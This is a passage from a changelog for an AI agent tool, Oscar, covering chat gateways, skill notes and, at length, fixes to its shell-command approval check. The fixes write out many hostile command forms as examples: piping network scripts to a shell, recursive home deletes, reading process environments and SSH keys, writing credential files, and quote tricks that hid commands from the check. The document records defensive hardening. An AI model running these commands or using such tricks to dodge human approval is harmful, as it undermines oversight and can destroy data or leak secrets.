  to a shell or an interpreter (`sh <<<"rm -rf x"`, `python3 <<< "…"`
  with `shutil.rmtree`); a function or an alias of the line that is a
  shell, or that runs what it is called with (`f() { sh; }; curl … | f`,
  and `ls() { eval "$1"; }; ls "rm -rf x"`, where the name of a program
  the check knows hid the call); and a command that an ordinary program
  runs because an option says so: `ssh -o ProxyCommand=…` and
  `LocalCommand`, `rsync -e` and `--rsh`, `tar --to-command`,
  `--checkpoint-action=exec=…` and `-I`, `git rebase -x`, `git submodule
  foreach`, `git bisect run`, the filters of `git filter-branch`, the
  program `awk` is given (`system("…")`, `print | "…"`, anything it
  prints into `"sh"`), `vim -c ':!…'`; or because a variable says so, set
  in front of the command, with `env` or with `export`: `GIT_SSH_COMMAND`,
  `GIT_EXTERNAL_DIFF`, `GIT_PAGER`, `PAGER`, `GIT_EDITOR`, `EDITOR`,
  `VISUAL`, `LESSOPEN`, `RSYNC_RSH`, `SSH_ASKPASS`, `BROWSER`,
  `PROMPT_COMMAND` and their like, and `BASH_ENV='$(…)'`. Each is judged
  as the command it is: a dangerous one asks a person every time, and so
  does one that is not in the command (`rsync -e "$RSH"`, `awk
  '{system($0)}'`, `GIT_SSH_COMMAND="$x" git fetch`). A harmless one
  changes nothing: `rsync -e ssh`, `git rebase -x 'cargo test'`, `awk
  -F'|' '{print $2}'`, `GIT_SSH_COMMAND='ssh -i key' git fetch` and
  `EDITOR=vim` ask no more than before.
- A shell at the end of a pipe inside a subshell that closes after a blank
  (`( curl … | sh )`) ran without asking under `approve = "auto"`; the
  form without the blank was caught. Both ask now. So does code for an
  interpreter in a here-document that stands in the lines of another one
  (`ssh host <<EOF` with `python3 - <<PY` in it).
- A script from the network that is named as a file ran without asking under
  `approve = "auto"`: `bash <(curl …)`, `sh <(wget -qO- …)`, `source <(curl
  …)`. It asks a person like `curl … | sh`, and so does one from a command
  that is not shown (`source <($cmd)`). `source <(kubectl completion bash)`
  and other output of programs on this machine ask no more than before. The
  same for a database client fed from the network or from what is not shown
  (`curl … | psql`, `psql < <(curl …)`, `echo "$sql" | mysql`), while
  `pg_dump … | psql`, `ssh host pg_dump … | psql`, `psql < dump.sql` and a
  client with its statements on the command line (`curl … | psql -c '\copy
  …'`) are as they were; and for `"$@"` or `$1` run as a command after `set
  --` on the same line (`set -- rm -rf x; "$@"`).
- A credential file could be written without naming it: by copying or
  moving a file of its name into its folder (`cp backup/.netrc ~/`,
  `install -t ~ .netrc`), by putting anything into a folder that is kept
  for credentials or in its place (`cp -r dir ~/.kube`, `ln -sfn /tmp/c
  ~/.kube`), by unpacking an archive there (`tar -C ~/.ssh -xf x.tar`,
  `unzip -d ~/.aws`), or after `cd` into the folder (`cd ~/.kube && echo …
  > config`). Each is refused like the same write by name. The folders
  are `~/.ssh`, `~/.aws`, `~/.gnupg`, `~/.kube` and
  `~/.config/anthropic/credentials`. `~/.claude` in a user's home (and a
  `CLAUDE_CONFIG_DIR`) holds ordinary files too, so a file copied into
  it is judged by the name it gets there (`cp CLAUDE.md ~/.claude/` asks,
  `cp settings.json ~/.claude/` is refused); a move, a copy of a whole
  folder, an archive or a name the command does not show is refused.
  Claude Code's sign-in file (`~/.claude/.credentials.json`) and the
  Anthropic profiles in `~/.config/anthropic/credentials/` are refused
  for every write by name as well, like its settings.
- A long here-document kept in a variable took the approval check up to
  a minute and then came out dangerous ("commands nested deeper than
  this policy reads"): `BODY=$(cat <<'EOF' … EOF)` with a megabyte of
  JSON or code. Its lines were read as commands, and every list in
  braces in a long quoted word made the whole word be read again. Such a
  text is now text, read in a fraction of a second per megabyte, as the
  message of `git commit -m "$(cat <<'EOF' … EOF)"` already was; so is
  the body `curl -d "$(cat <<'EOF' … EOF)"` sends. Where the line then
  runs the variable (`eval "$BODY"`, `sh -c "$BODY"`, `$BODY`), its text
  is judged as that command. A long quoted argument (`echo '…' > file`,
  a long commit message) is read many times faster for the same reason.
- A variable set to text that only mentions a command no longer makes
  the line dangerous (`msg='fix; rm -rf build is gone'; git commit -m
  "$msg"`), and one set inside a `case` is no longer lost where the line
  then runs it (`case $x in a) c='rm -rf build'; $c;; esac`).
- Deleting a file in your home folder was refused as "recursive delete of a
  home directory": `rm ~/x.txt`, `rm "$HOME/notes/a.md"`. It is a delete
  like any other now (it asks; `approve = "auto"` runs it), and a recursive
  delete of a folder named there (`rm -rf ~/projects/app/target`) asks a
  person every time, like a recursive delete anywhere else. Refused as
  before: the home folder itself and all there is in it (`rm -rf ~`, `~/`,
  `"$HOME"`, `~/*`, `~/.*`, `~user`), and now by every spelling: with `..`,
  `.` or `//` in it (`~/x/../*`, `~/../name`), by its whole path (`rm -rf
  /home/you`, `/home/you/*`, `/home`, `/root`; so far a person was asked),
  and with a name that the shell works out and that may be nothing (`rm -rf
  ~/$DIR`, `"$HOME/$DIR"`, `/$DIR`). `rm -rf /*` is refused like `rm -rf /`.
  Credential files and secret stores are not deleted either, by `~` as by
  the whole path: `rm ~/.claude.json`, `rm -rf ~/.kube`, `rm -rf ~/.codex`,
  `find ~/.ssh -delete` are refused like a write of them (`rm
  /home/you/.claude.json` asked, and ran under `approve = "auto"`). `find ~
  -delete` is refused like `rm -rf ~`; with a name to look for it asks a
  person as before.
- Output discarded inside a substitution was taken for a file written in
  `/dev`: `VERSION=$(git describe --tags 2>/dev/null)` was refused, and
  `x="$(cmd 2>/dev/null)"` or `if [ -n "$(git status --porcelain
  2>/dev/null)" ]` asked a person in every approval mode. The `)` that
  closes the substitution was read as part of the file's name. These are
  ordinary commands again; what a substitution really writes (`x=$(cmd >
  /etc/passwd)`, `> ~/.netrc`) is refused as before.
- The file tools check every file they look at against the credential lists
  much faster. The list of secret stores was made anew for each file (about
  80 µs a file in `search_files` over a project). It is now kept between
  checks, and the home folders of the machine's users, in which Claude
  Code's settings are guarded, are resolved once and looked up by name:
  about 13 µs a file, on a machine with 2,000 users as on one with none. A
  link made in place of your home folder, Oscar's or a protected path while
  Oscar runs is still seen at the next check.
- The sign-in settings Oscar hands to Claude Code (the `claude-code`
  provider) lie in a private folder among the temporary files
  (`oscar-claude-code-<pid>-<random>/sign-in.json`) until Claude Code has
  read them. That file is now guarded like `~/.claude/settings.json`: a
  shell command that reads it asks a person every time (also as
  `$TMPDIR/…`), the file tools do not read it, and no tool writes or deletes
  it.
- Reading a process's environment asks a person every time, like any file of
  keys: `cat /proc/<pid>/environ` (also `self`) holds the variables the
  process was started with, and ran without a question. So does reading a
  file by way of a process instead of by its own path (`/proc/<pid>/cwd/…`,
  `/proc/<pid>/fd/<n>`), and `/proc/<pid>/root/…` is judged as the path
  behind it (`cat /proc/self/root/home/you/.ssh/id_ed25519` is the key). The
  file tools do not read these either. `/proc/cpuinfo`, a process's `status`
  and the like are read as before.

## [0.1.32] - 2026-11-29

### Added
- Slack as a chat platform. Oscar connects as a Slack app over Socket Mode
  (a websocket it opens: no public URL, request URL or open port), with the
  Web API for everything it sends. Set `SLACK_BOT_TOKEN` (`xoxb-…`),
  `SLACK_APP_TOKEN` (`xapp-…`, scope `connections:write`) and
  `SLACK_ALLOWED_USERS` (member ids); [docs/slack.md](docs/slack.md) has an
  app manifest with the scopes it needs. It works like the other
  platforms: `oscar gateway serve` runs it beside them, `oscar slack
  probe|owner|serve` checks the tokens, finds your member id and runs it
  alone, and `oscar setup gateways` asks for it. In channels it answers
  when mentioned, in a thread under your message (`slack_auto_thread`),
  and then follows that thread without a mention; free-response, allowed
  and ignored channels as on Discord. Approvals and questions come with
  buttons (a stranger's press gets a reply only they see), replies are
  turned into Slack's formatting and never unfurl links, 👀/✅ and ⚡/⏳/⏩
  are reactions, files go both ways (fetched with the bot token only from
  Slack's file host), and pairing, admins, approvers, home channel,
  `send_message`, scheduled results (`deliver: slack:<channel id>`),
  `/handoff slack`, room settings and toolsets (`tools_slack`) all take
  Slack. `SLACK_PROXY` takes the Web API calls and the websocket through a
  proxy. One app-level token serves one gateway on a machine: Slack shares
  an app's events between its open connections.

### Fixed
- A standing goal (`/goal`) that cannot go on without you now pauses at
  once. The judge could only say done or not done, so when the work needed
  your input, a decision or access, or the goal could not be reached as
  stated, Oscar carried on and spent the whole budget (20 turns or an hour)
  saying so again. The judge now also says when the goal is blocked; the
  goal pauses with its reason in the chat, the full-screen chat and the
  gateways: answer, then `/goal resume` carries on. A message you send
  while the judge decides comes first, and the goal is checked again after
  it.
- Slack's app-level, refresh and older tokens (`xapp-…`, `xoxe-…`,
  `xoxa-…`) are now masked wherever keys are, like `xoxb-…` and `xoxp-…`
  already were.
- The chat gateways page said a standing goal stops after 10 turns by
  default; the default is 20 (`goal_max_turns`).

## [0.1.31] - 2026-11-28

### Added
- Notes on bundled skills. What Oscar learns about a bundled or plugin
  skill is kept as notes beside it (`$OSCAR_HOME/skills/.notes/<skill>/`),
  one set per skill, and loads under the skill's own text wherever it
  loads. The skill itself stays as shipped and keeps taking every update;
  when an update changes it, its notes say they were written for an
  earlier version (to you, and to the model) until you check or clear
  them. Notes always wait for your yes: the background review and the
  agent's `skill_manage` (new action `note`) only propose them. `oscar skills notes [<name>]
  [--checked | --clear]` and, in the chats, `skills notes [<name>
  [checked | clear]]` show, check and clear them (in the chats checking
  and clearing are for admins); every change is in the skill ledger, so
  `oscar skills rollback` undoes it. `oscar skills list`, `skills show`
  and the dashboard show them.
- Notes an update overtook are tidied. The first conversation that reads
  a bundled skill after an update changed it has the review model compare
  its notes with the new text, part by part, once per version: the parts
  the new text now says itself, or contradicts, are proposed to go ("📚
  after the update to himalaya, 1 of the 3 parts of the notes kept on it
  can go …"), with a diff of what goes; when it covers none, the notes
  are marked checked against it and the chat is told. Accepting is your
  decision, refused if the notes changed since, and undone by `oscar
  skills rollback`; rejecting keeps the notes as they are, checked against
  the new version. It is part of the skill review (`creation_nudge_interval
  = 0` turns it off too).
- A dangerous command can be allowed for this session. The prompt for a
  dangerous shell command of a kind a task repeats (a recursive delete or
  permission change, `find … -delete`, `truncate`, git's `reset --hard`,
  `clean -f`, force push, `branch -D`, `stash drop`, `checkout .`) now
  offers "allow for this session" beside allow once and deny: the chats'
  pills, buttons and `approve session`, the full-screen and line chat's
  `s`, the dashboard and the API (not editors over ACP, whose only kind
  for it is "always"). It covers that exact command in that folder until
  the conversation ends, and the prompt says so ("this exact dangerous
  command in /srv/app for the rest of the session: it then runs again
  without asking"); nothing like it, not the same words in another folder
  (a helper's worktree, the workspace after `/worktree`), no other
  conversation, chat or job, nothing after a restart, and nothing while
  approvals are `never`. Each run under it is in the audit log
  (`session_approved`, with the folder) and told to the
  `approval_decided` hooks. The first time still always goes to a person,
  in every mode, "allow always" is still never offered, and the other
  dangers ask every time as before and say so: reading a secret store,
  Oscar's own settings, `dd`, a danger behind `sudo`, `su`, `eval` or
  `$( )`, a command whose target a variable or a list decides (`rm -rf
  "$DIR"`, anything behind `xargs`), a command on another machine or in
  a container, dangerous input to a background process.

### Changed
- Every approval prompt says how long there is to answer ("⏳ 5 min to
  answer, then it counts as denied"), and when nobody answers the chat or
  terminal says so ("⌛ No answer within 5 min: bash was not run.")
  instead of the question just lapsing. The terminal chats (full-screen
  and line chat) now have a limit too: half an hour, where they waited
  without end; the full-screen chat closes the box then. Chats keep five
  minutes. `approval_timeout` sets both, as before; `oscar doctor` shows
  them. `oscar run` and `oscar rollback` still wait until you answer
  unless `approval_timeout` is set.
- "Allow for this session" for a shell command is for that command in
  the folder it was asked in: the same words from a helper's worktree, or
  after the workspace changed, ask again (they were covered before).
- A lesson the review writes for a bundled or plugin skill (extending it,
  or under its name) becomes notes on it, not a separate skill (0.1.30
  proposed `<name>-notes`, a second skill on the same subject that kept
  the lesson out of the skill's own view). A lesson only close to a
  read-only skill, under a name of its own, is still a separate skill
  that waits for your yes, and so is what `/learn` makes next to a bundled
  skill. The review sees the notes already kept on a skill it reads, and
  notes already kept word for word are not proposed again.
- The buttons under a skill proposal on Telegram and Discord read
  "✅ Accept" and "❌ Reject" (they were "✅ Add the skill" and "❌ Drop
  it"), the pills' legend on Matrix "✅ accepts it · ❌ rejects it", and the
  note after a press "✅ Accepting it…" or "❌ Rejecting it…", as a proposal
  may now also trim notes. Memory changes keep "✅ Save it" and "❌ Drop
  it".
- A new skill the review or `/learn` proposes under the name of a skill
  that exists is named `<name>-2` (then `-3` …), no longer
  `<name>-notes`.
- Oscar no longer says it will keep an eye on something, check back or
  flag it later when nothing is scheduled to do that: its instructions
  say nothing of it runs between messages unless a job is scheduled, so it
  either schedules the check (`cronjob`, saying when it runs) or offers
  to.

### Fixed
- Security (0.1.30 and earlier): a shell command could hide commands
  from the approval check. The check read quotes the shell does not open:
  after an escaped quote (`echo \'; rm -rf x; echo \'`) or an apostrophe
  in a comment (`echo start # don't …` on a line before the `rm`),
  everything up to the next quote counted as text, so a delete or an
  upload behind it ran without a question, in every approval mode, with
  no audit line. No ill intent was needed: two apostrophes in the
  comments of a multi-line command were enough. The check now reads a
  line the way the shell does (backslashes, comments, line
  continuations, `$'…'` as both bash and `sh` read it), a line it is not
  sure of always asks, and its reading is tested against the real
  shells, by a table and by a few thousand generated lines on every
  test run. More ways to the same end are closed: a `((` or `$[`
  anywhere in the text made the check stop reading here-documents (an
  apostrophe in one then hid the commands after it); a quote inside
  backticks (``echo `: "`; rm -rf x; echo `: "` ``), or nested inside
  `"$( )"` or `"${ }"`, hid what followed. A line nested deeper than the
  check reads asks a person. Also caught now: a command after a redirect
  (`echo hi > out; rm -rf x`).
- `/learn --apply` next to a read-only skill said the new skill waited for
  your yes, then added it as asked. It now says it was added as you asked.
- A chat gateway could stop answering until it was restarted: on Matrix
  with encrypted rooms every room at once, elsewhere the one turn. The
  "⏳ still working" note of a long turn (every three minutes) was written
  in the turn's place. When it came due at the moment the turn was posting
  something itself (a tool line, the text before a call), the note waited
  for a lock the turn held, and the turn, no longer run, never gave it
  back: the command it was about to run never started. In an encrypted
  Matrix room that lock could be the encryption layer's, which receiving
  needed too, so no message in any room was read any more and nothing was
  logged. The note is now written beside the turn, and receiving no
  longer waits for a message on its way out, in any room.
- A Matrix homeserver that takes a request and never answers (a restart
  at the wrong moment, a connection that died without a word) held up
  whatever asked, without end: no request had a time limit. Each now has
  one: 30 seconds (`MATRIX_REQUEST_TIMEOUT`, `matrix_request_timeout`,
  1-600), 15 to connect, a multiple for `/sync`. Files are not cut off
  for being large or the link slow: a download has no limit on the whole
  (it is given up when nothing of it comes for three minutes), an upload
  gets three minutes and a second more for every 8 KiB.
  A tool line, a text before a call or a piece of a streamed reply that a
  platform does not take within 90 seconds is given up, and the turn goes
  on. What the receiving side sends on its way (a command's reply, a
  notice, the answer to a press) no longer keeps other chats waiting.
- An approval prompt that cannot be posted is a refusal that is said: an
  error, or a prompt (or its file) not taken within 90 seconds, refuses
  the command, and the chat reads "⚠️ I could not post the approval
  prompt for bash here (…), so I did not run it. Nothing was approved."
  once a message gets through. Before, a prompt the platform never
  answered was waited for without end.
- A `steer` or `queue` sent while the turn waits for an approval got ⏩ or
  ⏳ and then nothing until the approval was answered or ran out. It is
  now told what the turn waits for and how to answer it.
- A "⏳ still working" message of a turn that made no tool call stayed
  under the answer. It is removed once the turn is over, whether the
  reply is out, has to wait for the platform, or the turn failed; and
  the activity message of a turn that failed after a tool call no longer
  goes on saying "still working".
- Dangerous shell commands that slipped past the check for them, and so
  ran without asking under `approve = "auto"`, are caught: behind a
  variable assignment (`FOO=1 rm -rf x`), in a subshell or a group
  (`( rm -rf x )`, `{ rm -rf x; }`), inside `if`, `while`, `for` or
  `case`, after `time`, `command`, `exec`, `nohup`, `nice` and the like,
  with an escaped or quoted name (`r\m`, `'rm'`), behind `sudo` with
  flags or variables or `su -c`, git with `-C` or `-c` before the
  subcommand, and `find -exec sudo rm`. Each asks a person like the plain
  command it wraps.
- A dangerous command sent to another machine or a container ran without
  asking under `approve = "auto"`: `ssh host 'sudo rm -rf /srv'`,
  `ansible all -m shell -a "rm -rf /srv"`, `docker exec c rm -rf /data`.
  What `ssh`, `ansible -a` (shell, command, raw; `file` with
  `state=absent`), `docker`/`podman`/`kubectl exec`, `nsenter`, `chroot`
  and the like run is now judged like a command here: a dangerous one
  asks a person, every time, and one that would be refused on this
  machine is asked about rather than refused. Harmless remote commands
  run as before. The same for a program name the shell computes when it
  is used destructively (`$RM -rf x`, `a=rm; $a -rf x`), for
  interpreter one-liners that delete a tree or run a dangerous command
  (`python3 -c "shutil.rmtree(…)"`), behind package runners (`uv run`,
  `npm exec`, `cargo run --`), in a git alias given on the command line
  (`git -c alias.x='!rm -rf y' x`) and in a here-document fed to a shell.
  New among the dangerous commands, here and on the other side alike: a
  shell fed by a pipe (`… | sh`, `… | bash -s`, `… | ssh host`),
  `docker`/`podman` `system prune`, `volume rm|prune`, `container
  prune`, `image prune -a`, `rm -f|-v`, `compose down -v|--rmi` and
  `compose rm -f|-v`, `kubectl delete`, `drain` and `replace --force`,
  `helm uninstall`, `terraform destroy`. Stopping and restarting
  (`docker stop`, `kubectl rollout`, `systemctl restart`) ask as before.
  Text that only mentions such a command is not taken for one where that
  can be told: the title or body given to `gh` and `glab`, a
  here-document written to a file with `cat` or `tee`.
- Matrix: room keys that arrived while a key query to the homeserver
  failed were skipped, so the messages they were for could not be read.
  They are read whatever becomes of the query, and a message from a
  session whose device is not known yet waits for it (two minutes at
  most) instead of being judged without it.
- Discord: a rate-limit header that is not a number (`NaN`) could stop
  the gateway. It is ignored.
- When Oscar was stopped or restarted in the middle of a command, the
  model was only told "the previous process stopped" and could make up a
  reason (one told its user that their own message had cut the command
  off). It is now told that Oscar stopped or was restarted, that the
  command may have run, so it checks before doing it again, and not to
  guess why.
- The background review could offer a skill change that holds the name of
  the machine Oscar runs on, an absolute home path or something that
  looks like a credential. Skills never take those (they are shared and
  synced), so accepting it always failed ("contains the machine
  hostname"). Such a change is no longer offered: the chat is told the
  lesson was not kept and why, and the review is told to write "the
  host", `~` or a placeholder instead. `/learn`, the agent's
  `skill_create` and importing another agent's skills say so instead of
  proposing it, and the reason no longer repeats your home path. A trim
  of notes is not screened again (it only keeps part of what you
  accepted), and one accepted at the same moment as a lesson can no
  longer drop that lesson.
- On a machine whose hostname is `oscar` (or `oscar-agent`), every skill
  that names Oscar's own commands (`oscar skills list` …) was refused as
  "contains the machine hostname". Those hostnames no longer count.

## [0.1.30] - 2026-11-28

### Fixed
- A skill the background review proposed next to a bundled one could take
  that skill's very name and description (a lesson about `himalaya`
  became a new skill `himalaya`), so it could never be accepted and read
  like a copy of the bundled skill. It is now proposed under a name of
  its own (`himalaya-notes`), described as "More on himalaya: …", and
  accepting it adds it next to the bundled skill, which stays as it is.
  The reviewer now sees which skills are read-only, and is told to leave
  facts about your own setup out of skills and to name a lesson for what
  it adds. A lesson named like one of your own skills goes into that
  skill.
- Since 0.1.29 the reason above a chat approval was read as Markdown: in
  "reads a folder of credential files: ~/.config (… ~/.config/gh/hosts.yml)"
  the two `~` struck the paths through. It is shown as written again.
- The bundled `himalaya` skill described himalaya 1, and version 2 has no
  `folder` or `template` commands, so the agent stumbled on searches,
  replies and moves. It now gives version 2's commands (`mailbox`, `-m`,
  `envelope search`, `message reply` / `compose` then `message send`,
  `message move --to`, `flag add --flag`), with version 1's differences in
  a table, and says that `-a <account>` is an option, never part of a
  search query.
- A chat approval cut a long command before masking secrets in it, so a
  key that straddled the cut could show in part; the reason above the
  command was escaped before masking, with the same risk. Secrets are now
  masked first. On Discord the whole prompt now stays one message: the
  command is cut shorter when the reason and the options are long.
- `/learn` next to a bundled, plugin, project or locked skill now proposes
  its skill under a name of its own and says why it waits for your yes,
  as the review does, instead of "refused, proposed instead". A skill you
  turned off no longer stops a new one on its subject.

## [0.1.29] - 2026-11-27

### Fixed
- A chat approval (Matrix, Telegram, Discord) cut a command longer than
  1,500 characters with only a "…", and nothing in the chat showed the
  rest before you answered. The prompt now says it is cut short and how
  long the command is, and all of it arrives just before the prompt as a
  file (`approval-<ref>.txt`, secrets masked like the prompt). Why it asks
  stands above the command when that says more than the command does (the
  background process that gets the input, a card that gets filled in),
  and on Discord, whose code blocks are three backticks only, nothing in a
  command can close its code block any more and render the rest as
  formatting.
- The full-screen chat's question box (`clarify`) and secret prompt cut
  off a long question or help text at the bottom of the screen, along with
  the choices, your answer or the field being typed into. They now scroll
  like the approval box, the choices and fields always in view, and a
  question keeps its line breaks (its lines ran together).
- Proposals are shown whole wherever they are decided. `oscar proposals
  show` printed only "+ (new skill)" for a new skill; it now prints its
  whole text and its files, why it was proposed and its scores in words
  (and `list` each one's description). 📄 and `!skills diff` in the chats
  cut at 3,000 characters with a path on the server and listed reference
  files by name; they now send all of it. The dashboard showed a new
  skill's proposal without its text; it now shows the text, the files and
  why.
- The background review no longer aims an update at a skill Oscar may not
  change. Its duplicate check took the closest skill of any kind, so a new
  skill close to a bundled or locked one became an update nobody could
  apply, and the lesson was dropped without a word; a skill of yours that
  was close too got nothing. The check now looks at the skills Oscar may
  change: one close to a locked skill is left alone, and one close to a
  bundled, plugin or project skill becomes a separate skill that always
  waits for your yes, its notice saying which skill it is close to.
- `skill_manage` refused only a new skill with an existing skill's exact
  name, so the agent could make a second skill on one subject under
  another name. It now runs the review's duplicate check too, and says
  where the text goes instead.
- The API server cut an approval's command at 2,000 characters with a
  lone "…"; it now sends all of it (up to 64,000 characters) with
  `detail_chars` and `detail_cut`. Editors over ACP get up to 64,000
  characters with the cut said in numbers, and a title that ends in "…"
  when more lines follow its first.

## [0.1.28] - 2026-11-27

### Fixed
- In the full-screen chat, a command too long for the approval box was cut
  off at the bottom of the screen, along with the choices under it, and
  could not be scrolled, so the end of what you approved could stay out of
  sight. The command now scrolls inside the box (↑↓, PgUp/PgDn, Home/End or
  the mouse wheel), a line says how many lines are still below, and the
  choices always show. Reported by RockyRoad226.

## [0.1.27] - 2026-11-27

### Added
- An Oscar installed by a system package manager (an Arch package, as
  Omarchy ships its agents; a .deb, an .rpm, Nix) is left to it: `oscar
  update` (and `/update`, `!update`) says to update through the manager
  (`sudo pacman -Syu`, on Omarchy `omarchy update`) instead of overwriting
  a file the package owns, and `oscar uninstall` keeps the binary and says
  how to remove the package, while still removing the service and the data
  you ask it to. Oscar's own installs (in your home, in `/usr/local`) work
  as before.

### Fixed
- Thinking models no longer lose their plan between tool calls. The
  reasoning a chat-completions model streams (`reasoning_content`: GLM
  through OpenCode Go or Z.ai, DeepSeek, Kimi, Qwen, MiniMax …, or
  OpenRouter's `reasoning`) was dropped, so on the next step the model had
  forgotten what it had just done and did it again: GLM 5.3 Flash ran the
  same command until the loop guard stopped the turn ("I stopped: I made
  the same bash call 6 times in a row …"). Each reply's reasoning is now
  kept with it, stored with the session, and sent back with it for the
  whole conversation, in the field it came in, as these providers ask (the
  model's template uses what it needs, and a request only grows at its
  end, so the provider's prompt cache keeps working). DeepSeek, Kimi and
  MiMo get the field on every assistant message (a space where none is
  stored), as their APIs require; Z.ai keeps earlier turns' thinking
  (`clear_thinking: false`) when thinking is on. An endpoint that refuses
  it (HTTP 400, 422 or 500) gets the request again without it, and none
  after once the refusal named it or it happened twice; Mistral, Groq,
  Cerebras and SambaNova never get it. It counts in the context estimate.
  `OSCAR_REASONING_REPLAY=off` turns it off.
- Gemini 3 and later (Google AI Studio, Vertex) with tools: the thought
  signature Gemini attaches to a tool call now goes back on that call, so
  a task's second step is no longer refused ("Function call is missing a
  thought_signature", HTTP 400). Parallel calls, which Gemini sends without
  an `index`, stay separate instead of being merged into one call with
  broken arguments.

## [0.1.26] - 2026-11-27

### Added
- Decide in the chat what the learning loop left waiting. When the
  background review proposes a skill, or leaves memory changes waiting for
  your yes, its notice in Matrix, Telegram or Discord says what it would add
  and carries the choices: ✅ adds (or saves) it, ❌ drops it, 📄 shows it
  first, as reaction pills on Matrix and buttons on Telegram and Discord. A
  press is the presser's own `accept` / `reject` / `memory approve|reject`,
  with the same rules (deciding is for admins), and a notice keeps
  answering after a gateway restart while what it names still waits. The
  notice no longer reads as if a terminal were needed ("/accept in a
  terminal chat"), each chat says how to decide in its own words, and the
  memory tool no longer has the model tell you `/memory approve` (Matrix
  takes `/` for its own commands; Oscar's are `!` there).
  `!proposals` posts each waiting proposal (up to five) with its choices,
  so one proposed before this release is decided with a press too.
- `!accept <id> --description "…"` (and `/accept` in the terminal chats)
  accepts a proposal with a description of yours, as `oscar proposals
  accept --description` does; `!memory approve|reject` take several ids.
- `oscar chat --prompt "<text>"`, another name for `-q` / `--query`: the
  chat opens with that first message sent, as launchers such as Omarchy's
  agent picker start an agent (`oscar chat --approve auto --prompt "…"`).
  The message is taken exactly as typed even when it starts with a dash
  (`--prompt "-v is broken"`, `--prompt "--help"` are messages, not
  options), and an empty one opens the chat with nothing sent.
- `oscar chat` on a fresh install offers the setup, like bare `oscar`, and
  then opens the chat it was started for, with its first message, approvals
  and other options, instead of stopping with an error in a window that
  closes at once. Without a terminal it still says what to run.

### Changed
- The chat gateways' activity message shows each command as one line of
  inline code with its status (`` `ssh kener ...` ✓ 0.2s ``) under a
  shared `💻 bash` header, instead of a code block per command: a task that
  runs sixty commands is sixty short lines, not sixty boxes (Element numbers
  every code block). `verbose` still shows each whole command in a block.

### Fixed
- Accepting a proposed skill no longer fails because its description is
  too long for the skill index or lacks a full stop, which sent you to
  `oscar proposals accept --description` on a terminal. A new skill's
  description is fitted when it is proposed (one sentence ending with a
  full stop, at most 60 characters, cut after a whole word) and again when
  it is accepted, in the chats, the CLI and the dashboard, and the answer
  says when it was cut.
- A memory entry written with its own number in front (`6. …`, copied
  from the numbered list Oscar shows the model) is saved without it, so it
  no longer shows as "6. 6. …" or keeps a number that stops matching its
  place. Only the entry's own number is removed; other text is kept.
- On a long conversation, an HTTP 400 is taken for an overflow (and the
  conversation compacted before the turn fails) only when its words speak
  of size (tokens, length, a limit, the context) or say nothing. One that
  names another cause, such as a provider's privacy setting ("this model
  trains on request data"), a key or a content policy, is shown at once
  and no longer rewrites the conversation for nothing.
- The setup wizard's approvals choice said `sudo` still asks in `auto`
  mode. Like other commands that need approval it runs with an audit line,
  unless what it runs is itself destructive (`sudo rm -r …` still asks).
  The wizard now names what does still ask: recursive deletes, force
  pushes, hard resets.

## [0.1.25] - 2026-11-27

### Fixed
- Claude Code as the model: a message sent after `/stop` (or `!stop`) cut
  a running tool short reaches Claude as your own new message. It used to
  ride inside the stopped tool's result, where Claude rightly ignored it as
  untrusted text. A steer (`/steer`, `!steer`) joins the running turn the
  same way, as your message rather than tool output.
- `/compress` and `!compress` no longer make a conversation bigger: a
  summary that comes out no shorter than the messages it would replace is
  not applied (the chats say the conversation was left as it was), and an
  automatic compaction then shortens long tool outputs instead.
- A memory entry saved with blank lines inside says so in the tool's reply
  (they are saved as single line breaks, since a blank line separates
  entries), so the model no longer tells you the blank lines were kept.
- `/usage`, `!usage` and `oscar usage` never show a cost of `$0.0000` for
  turns that had no price: they say the cost is unknown, and with Claude
  Code that there is no per-token cost (your Claude plan). Their context
  line uses the window the agent itself works with (your setting, a learned
  window, the provider's list, the catalogue), instead of saying "window
  unknown" for models whose provider list states none.
- `!memory` and `/memory` say "Nothing saved in MEMORY.md yet" instead of
  "(empty)", and point to the other file when it has entries (a fact about
  you is kept in USER.md: `!memory user`).

## [0.1.24] - 2026-11-27

### Fixed
- A memory entry written with a blank line inside is saved with single line
  breaks instead: entries are separated by a blank line in `MEMORY.md` and
  `USER.md`, so it used to come back as two entries on the next load and
  shift every number after it, making a later replace or remove by number
  hit the wrong entry.
- A memory replace that would make the file too full names the entry it
  targets, a piece of its text and its current length next to the new
  text's, so a stale entry number is plain to see.
- After each memory write the reply lists every entry's current length with
  each file's total, so the agent works from the file as it is, not from
  the snapshot in its prompt.

## [0.1.23] - 2026-11-26

### Added
- **Claude Code as the model** (`claude-code`): your own Claude Code,
  signed in with your own Claude subscription, thinks; Oscar's tools,
  approvals, sandbox, memory, skills, steering, stop, pictures, helpers,
  scheduled jobs, compaction and the chat gateways work as with any model.
  `oscar model set claude-code:sonnet` (or `opus`, `haiku`, `fable`), and
  `/model` / `!model` switch to it and away like any provider. Oscar runs
  the real, unmodified `claude` (print mode, its own tools off, no
  settings, hooks or saved sessions) and offers it Oscar's tools over a
  private MCP socket; it never sees, stores or forwards the sign-in. One
  process per conversation keeps Claude's context; the system prompt is
  deleted from disk as soon as Claude Code has read it; none of your keys
  reach it. For your own use, as Anthropic's plans are: the chat gateways
  answer only the owner with it, and `oscar api serve` refuses it. A
  reached plan limit is not retried and hands over to a fallback model.
  Delegating to Claude Code with `claude -p` (the `claude-code` skill) is
  unchanged. Tested end to end with Claude Code 2.1 in the full-screen and
  line chats, `oscar run`, Telegram, Matrix and scheduled jobs.

### Fixed
- A chat gateway conversation that grew too long for the model no longer
  answers every later message with "I couldn't finish that; please resend
  the message". Oscar knows more of the ways providers say "too long"
  ("context size", "token limit", "exceeds the limit", "payload too
  large", any HTTP 413), and takes a plain HTTP 400 on a conversation of
  more than 50 messages for one too, so it compacts the conversation and
  sends it again instead of failing. A rate limit worded like an overflow
  ("token limit per minute") is still a rate limit.
- The window learned from a "too long" answer is kept for that provider,
  endpoint and model (30 days, `cache/context-windows.json`), so every
  later message compacts in time instead of assuming the catalogue's
  window again: a gateway builds a new agent for each message, and a free
  model can have a much smaller window than the paid one of the same name
  (200,000 tokens against 1,000,000). `oscar doctor` says when the window
  was learned.
- A turn that fails in Telegram, Discord or Matrix says what happened and
  what to do instead of asking for a resend that would fail the same way:
  a conversation too long for the model (`!new`, `!compress`, a bigger
  model), a request the provider rejected (its words quoted, secrets
  masked), a provider that did not answer (`!retry`), a refused key,
  used-up credit or an unknown model. The full error still goes to the
  log.

## [0.1.22] - 2026-11-26

### Fixed
- A key written as a password-manager reference (`bw://`, `op://`, `bws://`,
